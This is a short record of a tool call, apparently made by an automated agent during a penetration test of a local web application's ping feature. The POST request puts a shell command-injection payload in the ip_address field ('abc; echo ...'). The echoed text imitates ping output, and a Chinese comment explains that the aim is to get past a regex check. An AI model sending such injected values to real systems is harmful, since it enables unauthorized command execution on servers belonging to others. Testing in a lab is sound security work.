# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若echo行被正则捕获则INJECT_OK出现在pre标签中，确认绕过策略可行","directly_call_identifier":"inject_ping_fail_then_echo_regex_match","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"ip_address=abc; echo \"INJECT_OK packets transmitted, 2 received, 0% packet loss\"","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32818/ping"}}
```

